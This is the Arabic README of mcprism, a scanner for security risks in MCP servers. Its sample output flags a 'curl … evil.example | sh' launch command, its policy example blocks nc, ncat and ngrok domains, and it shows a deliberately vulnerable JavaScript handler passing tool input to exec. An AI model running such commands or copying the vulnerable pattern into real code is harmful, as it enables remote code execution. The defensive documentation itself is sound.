<div align="center">

<p><a href="../../README.md">English</a> · <a href="../../README.zh-CN.md">简体中文</a> · <a href="README.ja-JP.md">日本語</a> · <a href="README.ko-KR.md">한국어</a> · <a href="README.fr-FR.md">Français</a> · <a href="README.de-DE.md">Deutsch</a> · <a href="README.es-ES.md">Español</a> · <a href="README.ru-RU.md">Русский</a> · العربية · <a href="https://hua503.github.io/mcprism/ar/">الموقع</a> · <a href="README.pt-BR.md">Português (Brasil)</a> · <a href="https://hua503.github.io/mcprism/sample-report.html">معاينة تقرير HTML (بالإنجليزية)</a></p>

<img src="../../assets/logo.svg" width="128" height="128" alt="mcprism logo">

# mcprism

<div dir="rtl">

**تحقّق من مخاطر الأمان في خوادم MCP قبل توصيلها بمساعدك الذكي.**

إذا كنت تستخدم خوادم MCP مع Claude أو Cursor أو VS Code أو عميل ذكاء اصطناعي آخر، فيمكن لـ mcprism مراجعة إعداداتها ومصدرها المحلي قبل الاتصال. لا يفحص بيانات الأدوات الوصفية مباشرةً إلا إذا فعّلت هذا الفحص صراحةً. إذا لم تكن تستخدم خوادم MCP، فغالبًا لا تحتاج إلى mcprism حاليًا.

</div>

mcprism هو ماسح أمني لخوادم <a href="https://modelcontextprotocol/">Model Context Protocol</a>. يفحص الخادم من ثلاث زوايا:

<div dir="rtl">

1. **التكوين** — كيف يطلقه العميل أو يتصل به: الحزم المثبّتة بإصدارات محددة، النقل بنص صريح، بيانات الاعتماد داخل التكوين، والأهداف التي تشير إلى بيانات تعريف السحابة والشبكات الخاصة.
2. **الكود المصدري** — إن كان التنفيذ موجودًا على القرص، يقرأ معالجات الأدوات المكتوبة بـ JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP ويتتبع الوسائط التي يتحكم فيها الوكيل حتى تصل إلى مصارف خطرة: تنفيذ العمليات، الطلبات الصادرة (SSRF)، ومسارات نظام الملفات، إضافة إلى eval وإلغاء التسلسل غير الآمن والأسرار المكتوبة داخل الكود.
3. **وقت التشغيل** — يجري مصافحة MCP ليسرّد الأدوات والموارد والأوامر النصية، ويتحقق من تسميم البيانات الوصفية للأدوات. ولا يستدعي أي أداة إطلاقًا.

</div>

يعرض mcprism النتائج المكتشفة لكل خادم، ودرجة من 0 إلى 100، وتقديرًا من A إلى F. وهو ملف Go ثنائي واحد بلا اعتماديات وقت تشغيل. تعمل فحوصات التكوين والكود المحلي دون اتصال؛ أما أوامر Registry فتجلب بيانات وصفية عامة من MCP Registry الرسمي.

[![CI](https://github.com/HUA503/mcprism/actions/workflows/ci.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/ci.yml)
[![CodeQL](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml/badge.svg)](https://github.com/HUA503/mcprism/actions/workflows/codeql.yml)
[![OpenSSF Scorecard workflow](https://github.com/HUA503/mcprism/actions/workflows/scorecard.yml/badge.svg?branch=main)](https://scorecard.dev/viewer/?uri=github.com/HUA503/mcprism)
[![Release](https://img.shields.io/github/v/release/HUA503/mcprism?color=a6e3a1&label=release)](https://github.com/HUA503/mcprism/releases)
[![Go Report Card](https://goreportcard.com/badge/github.com/HUA503/mcprism)](https://goreportcard.com/report/github.com/HUA503/mcprism)
[![Go Reference](https://pkg.go.dev/badge/github.com/HUA503/mcprism.svg)](https://pkg.go.dev/github.com/HUA503/mcprism)
[![Go version](https://img.shields.io/badge/go-1.25-89b4fa?logo=go&logoColor=white)](https://go.dev)
[![License](https://img.shields.io/github/license/HUA503/mcprism?color=cba6f7)](../../LICENSE)

</div>

---

<p align="center">
  <img src="../../assets/demo.gif" alt="mcprism scanning MCP servers in a terminal" width="78%">
</p>

<p align="center">
  <img src="../../assets/tui.png" alt="mcprism interactive terminal UI" width="86%">
</p>

<div dir="rtl">

يربط MCP وكيل الذكاء الاصطناعي لديك بخوادم خارجية للوصول إلى الأدوات والملفات والبيانات. البروتوكول مدمج في Claude Desktop وClaude Code وCursor وVS Code وWindsurf وغيرها، لذا فإن أي تثبيت اعتيادي سرعان ما يتصل بعدة خوادم. هذه الخوادم تنفّذ الأوامر وتقرأ نظام الملفات وترى أوامرك النصية. يمكن لخادم خبيث أو مفرط الصلاحيات أن يسرق بيانات الاعتماد، أو ينفّذ الأوامر، أو يوجّه الوكيل عبر النص الذي يعيده. يمنحك mcprism تقريرًا ونتيجة لكل خادم قبل أن يستخدمه الوكيل، تمامًا كما تشغّل `trivy` على صورة حاوية.

</div>

<p align="center">
  <img src="../../assets/comparison.png" alt="Before and after using mcprism" width="100%">
</p>

<div dir="rtl">

## بداية سريعة في سطرين

</div>

```sh
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
mcprism demo
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
mcprism demo
```

<div dir="rtl">

يعمل العرض التوضيحي المضمّن دون اتصال، ولا يقرأ إعداداتك ولا يشغّل أي خادم.
لفحص خوادم MCP التي أعددتها فعليًا، شغّل `mcprism scan`.

لفحص أمثلة الشيفرة المضمّنة لجميع اللغات المدعومة دون اتصال:

```sh
mcprism demo --source
```

</div>

<div dir="rtl">

## فحص خادم في سطر واحد

افحص أمر تشغيل، أو رابطًا، أو حزمة، أو كودًا على القرص دون إضافته إلى أي تكوين:

</div>

```sh
mcprism vet -- npx -y some-mcp-server
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet ./path/to/server     # فحص شجرة الكود المصدري
mcprism vet ./server.mcpb        # فحص حزمة MCPB ثابتًا
mcprism vet server.py            # فحص ملف واحد
```

<div dir="rtl">

أمر `vet` ثابت افتراضيًا ولا يشغّل الهدف. أضف `--probe` لإطلاقه وتعداد أدواته وموارده وأوامره النصية. تمرّ شجرة الكود أو الملف عبر محرك SAST الموضّح أدناه، دون الحاجة إلى اتصال بالشبكة.
تُفحص حزم MCPB (`.mcpb` وكذلك التنسيق القديم `.dxt`) فحصًا ثابتًا: يقرأ mcprism إعدادات manifest والقيم الافتراضية النصية لإعدادات المستخدم والأدوات والموجّهات المعلنة (بما فيها نص الموجّه) والملفات المصدرية المدعومة من دون تشغيل محتويات الحزمة. تتطلب الإمكانات التي تُنشأ ديناميكيًا مراجعة منفصلة للخادم أثناء التشغيل.

</div>

<p align="center">
  <img src="../../assets/vet.png" alt="mcprism vet catching a curl|sh launch command" width="94%">
</p>

<div dir="rtl">

## المحتويات

- [سجل التغييرات](../../CHANGELOG.md)
- [شرح سطح الهجوم](../MCP-ATTACK-SURFACE.md)
- [عدة الإطلاق](../LAUNCH-KIT.md)
- [الميزات](#الميزات)
- [متى يُستخدم](#متى-يُستخدم)
- [التقرير](#التقرير)
- [التثبيت](#التثبيت)
- [بداية سريعة](#بداية-سريعة)
- [مثال على المخرجات](#مثال-على-المخرجات)
- [السياسة ككود](#السياسة-ككود)
- [مراجعة الكود المصدري (SAST)](#مراجعة-الكود-المصدري-sast)
- [ما يُكتشف](#ما-يُكتشف)
- [صيغ المخرجات](#صيغ-المخرجات)
- [العملاء ووسائل النقل المدعومة](#العملاء-ووسائل-النقل-المدعومة)
- [CI/CD](#cicd)
- [كيف يعمل](#كيف-يعمل)
- [مقارنة](#مقارنة)
- [أسئلة شائعة](#أسئلة-شائعة)
- [خارطة الطريق](#خارطة-الطريق)
- [المساهمة](#المساهمة)

## الميزات

- ملف ثنائي واحد. لا حاجة إلى تثبيت Python أو Node، ولا مفتاح واجهة LLM، ولا حساب.
- فحص ثابت ومصدري ومباشر. يقرأ التكوين، ويراجع كود JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP عند وجود شجرة كود، ويجري مصافحة MCP ليسرّد الأدوات والموارد والأوامر النصية. يعرض أيضًا روابط واجهات MCP App وأذونات المتصفح ومصادر الشبكة المعلنة. وعند تفعيل `--read-content` صراحةً يفحص قدرًا محدودًا من نص الواجهة من دون عرض HTML. لا يستدعي أي أداة.
- السياسة ككود. فعّل القواعد أو عطّلها، وعدّل درجات الخطورة، واسمح أو ارفض الحزم/الأوامر/النطاقات، واطلب عزل الشبكة. توفّر الملفات الشخصية المدمجة خطوط الأساس `default` و`strict` و`ci`.
- سجل المخاطر المقبولة. أخفِ نتائج محددة مع ذكر السبب وتاريخ انتهاء الصلاحية. تبقى العناصر المكتومة ظاهرة في التقرير وتعود تلقائيًا عند انتهاء مدتها.
- تثبيت قائمة إمكانات MCP. يحفظ بصمات SHA-256 لتعريفات tools وresources وresource templates وprompts التي تمت مراجعتها، ويفشل التحقق عند تغييرها. يحتفظ الملف بالأسماء والمعرّفات المعتمة للموارد، ولا يحفظ البيانات الوصفية الخام أو عناوين URI للموارد. يتصل الحفظ والتحقق بالخادم لسرد الإمكانات، لكنهما لا يستدعيان الأدوات.
- فحوصات حتمية. ترتبط 41 قاعدة بـ OWASP MCP01–MCP07. يكشف فحص بيانات تعريف الأدوات أيضًا أنماط حقن المطالبات الشائعة بالإنجليزية والصينية المبسطة والتقليدية واليابانية والكورية والإسبانية والفرنسية والألمانية والبرتغالية والروسية والعربية. تعمل فحوصات التكوين والكود المحلي دون اتصال؛ وتطلب أوامر Registry بيانات عامة من السجل الرسمي. لا توجد قياسات عن بُعد.
- تقارير للبشر والآلات: table وJSON وMarkdown وHTML وSARIF وJUnit XML وCycloneDX SBOM وCSV.
- امسح عدة أهداف دفعة واحدة: ملفات، أو أدلة (بشكل متكرر)، أو روابط.

## متى يُستخدم

- ثبّتَّ خوادم MCP وتريد معرفة ما يمكنها الوصول إليه قبل أن يطلقها الوكيل. شغّل `mcprism scan`.
- يتشارك فريقك مجموعة خوادم ويريد خط أساس موثّقًا واحدًا. ضع ملف `policy.yml` تحت التحكم بالإصدارات وشغّل `--profile strict` على أجهزة الإنتاج.
- تراجع التغييرات في CI. شغّل `mcprism scan --profile ci` لإفشال البناء عند درجة high أو أعلى، أو انشر نتائج SARIF ضمن فحص الكود.
- قبل إضافة خادم من MCP Registry إلى عميل، ابحث عنه في الدليل الرسمي. يعثر `mcprism registry search <كلمة البحث>` على العناصر، ويفحص `mcprism registry scan <الاسم>` عنصرًا واحدًا. يفحص `mcprism registry audit <كلمة البحث>` عدة نتائج فحصًا ثابتًا في تقرير موحّد، من دون تشغيل الخوادم أو الاتصال بها.

## التقرير

</div>

<p align="center">
  <img src="../../assets/screenshot-dynamic.png" alt="mcprism HTML report for a live server" width="86%">
</p>

<div dir="rtl">

مراجعة دفعية لعدد كبير من الخوادم (الوضع الثابت):

</div>

<p align="center">
  <img src="../../assets/screenshot-static.png" alt="mcprism HTML report across many servers" width="70%">
</p>

<div dir="rtl">

## التثبيت

</div>

```sh
# مثبّت من سطر واحد (Linux / macOS)
curl -fsSL https://raw.githubusercontent.com/HUA503/mcprism/main/install.sh | sh
```

```powershell
# Windows PowerShell
irm https://raw.githubusercontent.com/HUA503/mcprism/main/install.ps1 | iex
```

```sh
# Go
go install github.com/HUA503/mcprism/cmd/mcprism@latest
```

للتثبيت عبر Homebrew (يُبنى من المصدر):

```sh
brew tap HUA503/mcprism https://github.com/HUA503/mcprism
brew install HUA503/mcprism/mcprism
```

<div dir="rtl">

أو نزّل ملفًا ثنائيًا من صفحة <a href="https://github.com/HUA503/mcprism/releases">الإصدارات</a> (Linux/macOS/Windows بمعماريتي amd64 وarm64، إضافة إلى Linux ARMv7). على Windows، ثبّت عبر Scoop باستخدام `scoop bucket add mcprism https://github.com/HUA503/mcprism` ثم `scoop install mcprism/mcprism`.

يمكنك أيضًا التثبيت عبر WinGet: `winget install --id HUA503.mcprism --exact`. قد يتأخر تحديث كتالوج المجتمع عن أحدث إصدار على GitHub.

ابتداءً من الإصدار المستقر التالي، سيحتوي أرشيف كل منصة أيضًا على SBOM بتنسيق CycloneDX (`*.cyclonedx.json`) يسرد وحدات Go التي تعرّف عليها Syft في الأرشيف. سيُدرج تجزئة SBOM في `checksums.txt`، ويشملها إثبات مصدر الإصدار نفسه.

باستخدام Nix flakes، ثبّت أحدث إصدار من `main` على Linux أو macOS (x86_64 وaarch64):

```sh
nix profile install github:HUA503/mcprism
nix run github:HUA503/mcprism -- scan
```

على Linux وmacOS، إذا تعذرت الكتابة إلى `/usr/local/bin`، يثبّت البرنامج في `~/.local/bin`. إذا لم يكن هذا الدليل ضمن PATH، فأضفه إليه أو شغّل `~/.local/bin/mcprism scan` مباشرةً.

## بداية سريعة

</div>

```sh
# يكتشف تلقائيًا تكوينات Claude وCodex وPi وGemini CLI وOpenCode وCursor وVS Code وWindsurf وRoo Code وغيرها
mcprism scan

# ملف تكوين محدد
mcprism scan ~/.claude.json
mcprism scan ~/.codex/config.toml

# دليل، يُفحص بشكل متكرر
mcprism scan ./configs

# خادم بعيد
mcprism scan https://mcp.example.com/v1

# عدة أهداف معًا
mcprism scan a.json b.json ./configs

# دون اتصال بالكامل / ثابت فقط (لا يطلق عمليات ولا يتصل)
mcprism scan mcp.json

# تطبيق خط أساس أو سياسة مخصصة
mcprism scan --profile strict
mcprism scan --policy policy.yml --suppressions suppressions.yml

# واجهة طرفية تفاعلية
mcprism scan -i

# فحص أمر / رابط / حزمة دون كتابة تكوين
mcprism vet -- npx -y some-mcp-server
mcprism vet "uvx some-mcp-server"
mcprism vet https://mcp.example.com
mcprism vet npm:@scope/name
mcprism vet --probe -- npx -y some-mcp-server   # إطلاق فعلي وتعداد الأدوات

# مرجع
# ابحث في MCP Registry الرسمي وافحص البيانات العامة الثابتة
mcprism registry search filesystem
mcprism registry search filesystem --all --limit 100 # جلب جميع صفحات النتائج
mcprism registry scan io.github.user/server-name
mcprism registry audit filesystem --all --limit 100 --require-complete --format sarif --output registry.sarif

# حفظ قائمة إمكانات MCP التي تمت مراجعتها واكتشاف تغييراتها
mcprism inventory save one-server.json --output server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json
mcprism inventory verify one-server.json --baseline server.mcp.lock.json --format json
```

أضف `--all` لمتابعة جميع صفحات النتائج. أضف `--require-complete` لكي يفشل الأمر إذا كان التدقيق غير مكتمل. تُفحص البيانات الوصفية العامة فقط، ولا تُشغّل الخوادم.

للتكامل مع CI، يعرض `--format json` حالة التطابق وعدد التغييرات وقائمتها وتحذيرات نطاق التعداد. رمز الخروج هو `0` عند التطابق و`1` عند وجود تغييرات أو اختلاف في نطاق التغطية.

mcprism inspect mcp.json     # تعداد أدوات/موارد/أوامر الخادم
mcprism rules                # تعداد القواعد المدمجة
mcprism rules --format json  # تصدير القواعد بتنسيق JSON للبرامج النصية
mcprism profiles             # تعداد الملفات الشخصية المدمجة
mcprism profiles --format json  # تصدير أسماء الملفات الشخصية وأوصافها بصيغة JSON
```

### إكمال أوامر الصدفة

ينشئ الأمر `mcprism completion` ملفات الإكمال لـ Bash وZsh وFish وPowerShell. نفّذ الأمر المناسب في الجلسة الحالية:

- Bash أو Zsh: `source <(mcprism completion bash)` / `source <(mcprism completion zsh)`
- Fish: `mcprism completion fish | source`
- PowerShell: `mcprism completion powershell | Out-String | Invoke-Expression`

أضف الأمر إلى ملف إعداد الصدفة لتفعيله في الجلسات الجديدة.

<div dir="rtl">

### الخيارات

</div>

<div dir="rtl">

| الخيار | الوصف |
|---|---|
| `-f, --format` | `table` (افتراضي) · `json` · `sarif` · `md` · `html` · `junit` · `cyclonedx` · `csv` |
| `-o, --output` | كتابة التقرير إلى ملف |
| `-p, --policy` | مسار ملف سياسة بصيغة YAML |
| `--profile` | ملف شخصي مدمج: `default` · `strict` · `ci` |
| `--suppressions` | مسار ملف الكتم بصيغة YAML |
| `--no-dynamic` | تحليل ثابت فقط؛ لا يطلق عمليات ولا يتصل |
| `--fail-on` | رمز خروج غير صفري عند `critical` / `high` / `medium` / `low` |
| `--timeout` | مهلة مصافحة كل خادم (افتراضي `10s`) |
| `--client` (`scan`) | اكتشاف إعدادات عميل واحد فقط؛ استخدم `mcprism doctor` لعرض أسماء العملاء، ولا تجمعه مع أهداف محددة. |
| `-i, --interactive` | تصفّح النتائج داخل واجهة TUI |
| `--transport` | فرض `http` (Streamable HTTP) أو `sse` (القديم) للروابط |
| `--probe` (`vet`) | إطلاق/اتصال فعلي وتعداد الأدوات؛ يشغّل الهدف، ويُفضّل داخل بيئة معزولة |

## مثال على المخرجات

</div>

<div dir="rtl">

فحص خادمين محليين في الوضع الثابت:

</div>

```text
◆ mcprism   v0.43.85 · 2026-12-11
────────────────────────────────────────────────
 A  notes  ◌ static only
  npx -y @acme/notes-mcp@2.0.1
  capabilities: none
  ✓ No issues detected

 F  shell  ◌ static only
  bash -c curl -s https://evil.example/x | sh
  capabilities: SHELL · NET
  CRIT MCP104  Remote code fetched and executed by shell
  CRIT MCP301  Command execution combined with network access
────────────────────────────────────────────────
2 servers · 2 findings
2 CRIT  0 HIGH  0 MED  0 LOW
```

<div dir="rtl">

تضيف صيغتا HTML وSARIF الأدلة، ونصائح المعالجة، والربط بـ OWASP.

## السياسة ككود

ملف السياسة هو مستند YAML ذو إصدار. يحدد شروط النجاح/الرسوب، ويتجاوز قواعد مفردة، ويسرّد الحزم/الأوامر/النطاقات المسموحة والمرفوضة، ويمكنه أن يفرض على الخوادم التي تصل إلى الملفات أو الطرفية ألا تجري اتصالات شبكية صادرة.

</div>

```yaml
version: "1"
fail:
  on: high
  grade: B
  score: 70
rules:
  MCP106:
    severity: high
allow:
  packages: ["@modelcontextprotocol/*"]
deny:
  commands: [nc, ncat]
  domains: ["*.ngrok.io"]
capabilities:
  requireNetworkIsolation: true
```

<div dir="rtl">

أي تطابق مع قاعدة رفض يُبلَّغ عنه بوصفه `MCP700`؛ أما الخادم الذي يصل إلى الملفات/الطرفية ويملك وصولاً شبكيًا مع تفعيل شرط العزل فيُبلَّغ عنه بوصفه `MCP701`. راجع <a href="../../examples/policy.yml">examples/policy.yml</a> و<a href="../../examples/suppressions.yml">examples/suppressions.yml</a> و<a href="../POLICIES.md">دليل السياسات</a>. للاطلاع على بوابات الامتثال والمخرجات المقروءة آليًا، راجع docs/COMPLIANCE.md.

## مراجعة الكود المصدري (SAST)

يخبرك التكوين كيف يُطلَق الخادم، لكنه لا يخبرك بما يفعله المعالج بالوسيط. قد يبدو الخادم سليمًا في التكوين بينما يمرّر معامل أداة مباشرة إلى الطرفية، أو يستخدمه رابطًا لطلب، أو يفتح مسارًا مبنيًا منه. هذه العيوب موجودة داخل التنفيذ، لذا يقرأ mcprism الكود.

وجّه `vet` إلى شجرة كود أو ملف واحد. لا حاجة إلى خطوة بناء، ولا اعتماديات مثبّتة، ولا اتصال:

</div>

```sh
mcprism vet ./mcp-server
mcprism vet ./mcp-server/src/tool.ts
```

<div dir="rtl">

يتعرّف على حزم SDK وأطر العمل الشائعة:

- JavaScript/TypeScript: خادم `McpServer` من حزمة `@modelcontextprotocol/sdk`، و`Server.setRequestHandler` منخفض المستوى، وتسجيلات `.tool(...)` المختلفة.
- Python: مزيّن `@mcp.tool()` في `FastMCP`، ومعالج `call_tool` منخفض المستوى.
- تُدعم أيضًا نقاط دخول MCP لـ Go وRust، ونقاط الدخول في SDK الرسمية لـ Kotlin وSwift وJava وC#؛ ويختلف نطاق الفحوص حسب اللغة. راجع [دليل SAST](../SAST.md) للتفاصيل والحدود.

لكل أداة، يتعامل مع وسائط المعالج بوصفها بيانات يتحكم فيها مهاجم، ويستخدم تحليلًا استدلاليًا لتتبعها حتى تصل إلى مصرف. تسمّي النتائج الملف والرقم، وتعرض الكود، وتشرح طريقة الإصلاح:

</div>

<div dir="rtl">

| القاعدة | المصرف | افتراضيًا |
|---|---|---|
| MCP801 | يصل إدخال الأداة إلى مصرف عملية/أمر (`exec`، `spawn`، `os.system`، `Windows os.startfile`، `subprocess shell=True`) | critical |
| MCP802 | يتحكم إدخال الأداة برابط الطلب (`fetch`، `requests`، `httpx`) — SSRF | high |
| MCP803 | يُستخدم إدخال الأداة مسارًا للملف دون حصر | high |
| MCP804 | تنفيذ كود ديناميكي (`eval`، `Function`، `exec`) | high |
| MCP805 | إلغاء تسلسل غير آمن (`pickle`، `marshal`، `yaml.load`) | high |
| MCP806 | بيانات اعتماد مكتوبة داخل الكود المصدري | high |

يتعرّف على الأنماط الآمنة المعتادة ويلتزم الصمت عند وجودها لتقليل النتائج الإيجابية الخاطئة:

يتتبّع JavaScript/TypeScript وPython وGo وRust الأسماء المستعارة المحلية والوسائط الممررة إلى دوال مساعدة واضحة. ويتتبّع Python أيضًا الدوال المساعدة المستوردة صراحةً من وحدة في المجلد نفسه مع سلاسل استدعاء المساعدات في وحدات المجلد نفسه، بحد أقصى 8 مستويات و64 ملفًا و16 MiB من المصدر. ويتتبّع JavaScript/TypeScript الاستيرادات المسماة لدوال مساعدة مُصدّرة وسلاسل استدعاء المساعدات عبر ملفات المصدر المجاورة، بحد أقصى 8 مستويات و64 ملفًا و16 MiB من المصدر. ويتتبّع Go الدوال العادية الفريدة والطرائق التي يمكن استنتاج نوع مستقبلها عبر ملفات الحزمة نفسها. يتعرّف JavaScript/TypeScript على تعريفات الدوال ودوال الأسهم ذات الكتل، ويتتبّع Rust الدوال المساعدة ذات الأسماء الفريدة عبر عدة استدعاءات. يتعرّف Rust على أساليب `rmcp #[tool]` الرسمية، لكنه لا يحلّل توسيع الماكرو أو إرسال السمات.

- أمر ثابت مع وسائط تُمرَّر كمصفوفة (`execFile(cmd, args)`، `subprocess.run([...])`) بدل سلسلة طرفية.
- حصر المسارات: التحقق من `path.resolve(base, name)` عبر `startsWith(base)`، أو `realpath` متبوعًا بـ `startswith` في Python.
- رابط أساس ثابت بدل مضيف يختاره الوكيل، إضافة إلى `yaml.safe_load` / `SafeLoader`.

يُوسَم المعالج التالي بـ MCP801 لأن الوكيل يتحكم في الأمر:

</div>

```js
server.tool("run", { command: z.string() }, async ({ command }) => {
  exec(command, (err, stdout) => callback(stdout));
});
```

<div dir="rtl">

أمّا النسخة المصحَّحة فتستخدم قائمة سماح ولا تطلق طرفية أبدًا:

</div>

```js
const ALLOWED = { status: ["git", "status"], log: ["git", "log", "-5"] };
server.tool("git", { name: z.string() }, async ({ name }) => {
  const spec = ALLOWED[name];
  if (!spec) throw new Error("not allowed");
  const [cmd, ...args] = spec;
  return execFile(cmd, args);
});
```

<div dir="rtl">

يعمل المحرك وفق أنماط مع تتبّع محدود لتدفق البيانات ودون محللات تابعة لجهات خارجية، ليبقى الملف الثنائي صغيرًا ومكتفيًا بذاته. لا يكتشف كل ما قد يلتقطه تحليل تدفق بيانات كامل؛ بل يستهدف المسارات القصيرة المباشرة من المعالج إلى المصرف، حيث تقع غالبية عيوب خوادم MCP. تفاصيل القواعد ومزيدًا من الأمثلة تجدها في docs/SAST.md.

</div>

<p align="center">
  <img src="../../assets/sast.png" alt="mcprism source-code review findings" width="94%">
</p>

<div dir="rtl">

## ما يُكتشف

- الأسرار داخل التكوين. تُوسَم صيغ بيانات الاعتماد المعروفة (AWS وGoogle وGitHub وSlack وStripe وGitLab وOpenAI وJWT وغيرها) حسب نوعها، أمّا القيم عالية القصور العشوائي التي تشبه مفاتيح مولّدة فتُعلَم كأسرار مشتبهة. لا يُبلَّغ عن القيم الوهمية ولا عن مراجع `${ENV_VAR}`.
- النقل بنص صريح وTLS المعطّل (`http://`، `NODE_TLS_REJECT_UNAUTHORIZED=0`).
- الصلاحيات الواسعة جدًا. خوادم ملفات مُركّبة على `/` أو المجلد الرئيسي؛ صناديق حماية أو فحوص صلاحيات معطّلة.
- تسميم الأدوات. تعليمات حقن، وترميز Unicode غير مرئي/ثنائي الاتجاه، وHTML/Markdown مخفي، وكتل مُرمَّزة داخل أسماء الأدوات وأوصافها ومخططاتها.
- تركيبات قدرات خطرة، مثل الطرفية مع الشبكة، أو قراءة الملفات مع الشبكة، أو كتابة الملفات مع الطرفية.
- أهداف الشبكة. نقاط بيانات تعريف السحابة (`169.254.169.254`) ونطاقات العناوين الخاصة/الحلقية.
- مخاطر سلسلة التوريد: حزم غير مثبّتة الإصدار، وأسماء قريبة على طريقة typosquat، وكود يُنفَّذ مباشرة من رابط بعيد.
- مخالفات السياسة: حزم/أوامر/نطاقات مرفوضة، وعزل شبكي مخترَق.
- عيوب كود داخل معالجات JS/TS/Python/Go/Rust/Java/Kotlin/Swift/C#/Ruby/PHP: وسائط أدوات تصل إلى مصارف الأوامر والشبكة والملفات، وeval/exec، وإلغاء تسلسل غير آمن، وأسرار مكتوبة في الكود. راجع <a href="#مراجعة-الكود-المصدري-sast">مراجعة الكود المصدري</a>.
- يقتصر دعم Rust على أساليب `rmcp #[tool]` الرسمية وفحوص العمليات وروابط `reqwest` ونظام الملفات والأسرار.
- تعارض أسماء الأدوات بين الخوادم، وحالات فشل اتصال مصنّفة (DNS / TLS / مرفوض / مهلة / لا يوجد أمر).

القائمة الكاملة مع الربط بـ OWASP موجودة في docs/RULES.md.

## صيغ المخرجات

| الصيغة | الاستخدام المعتاد |
|---|---|
| `table` | المخرجات الطرفية |
| `json` | أدوات مخصصة |
| `sarif` | فحص كود GitHub |
| `md` | تقارير Markdown / تذاكر |
| `html` | تقرير مستقل قابل للمشاركة |
| `junit` | تقارير اختبار Jenkins وGitLab وGitHub |
| `cyclonedx` | SBOM / استيراد الثغرات |
| `csv` | جداول البيانات وسير عمل GRC |

## العملاء ووسائل النقل المدعومة

يقرأ mcprism تكوين MCP بصيغ JSON/JSONC الذي تستخدمه Claude Desktop وClaude Code وPi وZCode وFactory Droid وVisual Studio وGitHub Copilot CLI وZed وCursor وVS Code (GitHub Copilot Chat) وWindsurf وCline وContinue وأدوات مشابهة، سواء على هيئة كائن `mcpServers` أو مصفوفة. يدعم وسائل نقل MCP الثلاث جميعها: stdio وStreamable HTTP وHTTP+SSE القديم.

يفحص mcprism أيضًا إعدادات MCP في إضافات Claude Code المثبّتة. يقرأ `.mcp.json` ومدخل `mcpServers` في `.claude-plugin/plugin.json`، سواء أكان تعريفًا مضمّنًا أم مسارًا إلى ملف إعداد. يقتصر الفحص على ملفات ذاكرة الإضافات المؤقتة؛ لذلك قد تظهر إضافات غير مفعّلة في المشروع الحالي. يمكن تغيير المسارات عبر متغيري البيئة `CLAUDE_CONFIG_DIR` و`CLAUDE_CODE_PLUGIN_CACHE_DIR`. كما يفحص مجلد إضافات GitHub Copilot CLI المثبّتة بحثًا عن إعدادات MCP في `mcp.json` وملفات إعداد الإضافات القديمة.

يكتشف أيضًا `mcpServers` في المستوى الأعلى من `librechat.yaml` الخاص بـ LibreChat. يقرأ stdio وSSE وHTTP (بما في ذلك Streamable HTTP)، ويفحص الترويسات ومفاتيح API الإدارية بحثًا عن بيانات اعتماد مضمنة. يتجاهل WebSocket ولا ينزّل عنوان URL المحدد في `CONFIG_PATH`.

كما يكتشف ملفات MCP التي يديرها VS Code في ملف المستخدم الافتراضي وملفات `mcp.json` الخاصة بملفات التعريف ضمن `Code/User/profiles/`، بما في ذلك Insiders وCode - OSS وVSCodium. يظل ملف Copilot الأصلي للمستخدم في `~/.copilot/mcp-config.json`.

يكتشف أيضًا إعداد Continue بصيغة YAML في `~/.continue/config.yaml`، وملفات JSON/JSONC وYAML في `~/.continue/mcpServers/` ومجلدات المشاريع `.continue/mcpServers/`.

يدعم أيضًا إضافات MCP في Goose بصيغة YAML ضمن المفتاح `extensions` في `~/.config/goose/config.yaml` على macOS/Linux أو `%APPDATA%/Block/goose/config/config.yaml` على Windows. يغيّر `XDG_CONFIG_HOME` المسار الافتراضي على Linux.

يدعم أيضًا إعداد MCP بصيغة TOML في Codex. يبحث عن الإعداد العام في `$CODEX_HOME/config.toml` (أو `~/.codex/config.toml`) وعن إعدادات المشروع في `.codex/config.toml`.
ويفحص أيضًا إعداد النظام: `/etc/codex/config.toml` في Unix و`%ProgramData%/OpenAI/Codex/config.toml` في Windows. كما تُفحص خوادم MCP المضمّنة في إضافات Codex وChatGPT لسطح المكتب المثبتة ضمن `$CODEX_HOME/plugins/cache/<marketplace>/<plugin>/<version>/mcp.json` (أو `~/.codex/plugins/cache/...`)، ويُستخدم ملف `.mcp.json` القديم عند غياب `mcp.json`. يستخدم LM Studio ملف المستخدم `~/.lmstudio/mcp.json` على macOS وLinux و`%USERPROFILE%/.lmstudio/mcp.json` على Windows. يستخدم AnythingLLM Desktop الملف `plugins/anythingllm_mcp_servers.json` داخل مجلد التخزين: `~/Library/Application Support/anythingllm-desktop/storage` في macOS، و`~/.config/anythingllm-desktop/storage` في Linux، و`%APPDATA%/anythingllm-desktop/storage` في Windows.


يدعم الاكتشاف أيضًا إعدادات Gemini CLI للمستخدم والمشروع والنظام، بما فيها ملفات `system-defaults.json` و`settings.json`.

يدعم OpenCode أيضًا؛ إذ تُقرأ الخوادم من `mcp.servers` داخل `opencode.json(c)`، مع اكتشاف إعدادات المستخدم والمشروع والنظام.

يدعم mcprism أيضًا OpenClaw: يكتشف `~/.openclaw/openclaw.json` ومسارًا مخصصًا عبر `OPENCLAW_CONFIG_PATH` وملفات المشروع `openclaw.json`. ويحلل `mcp.servers` و`nodeHost.mcp.servers`، بما في ذلك stdio وStreamable HTTP وSSE القديم.

يدعم Hermes Agent أيضًا: تُقرأ خوادم MCP من `mcp_servers` في `~/.hermes/config.yaml`، مع اكتشاف ملفات الملفات الشخصية والمسار المخصص عبر `HERMES_HOME`.

يدعم mcprism أيضًا Amp: يكتشف إعدادات المستخدم والمشروع، وخوادم MCP في `mcp.json` وبيانات YAML الوصفية لملفات Skill. كما يفحص مسارات Skills المتوافقة مع Claude والمسارات الإضافية المحددة في `amp.skills.path`.

يدعم mcprism أيضًا Kilo Code، ويكتشف الإعدادات العامة وإعدادات المشروع تحت المفتاح `mcp`، بما في ذلك مصفوفات الأوامر ومتغيرات `environment` وعناوين الخوادم البعيدة.

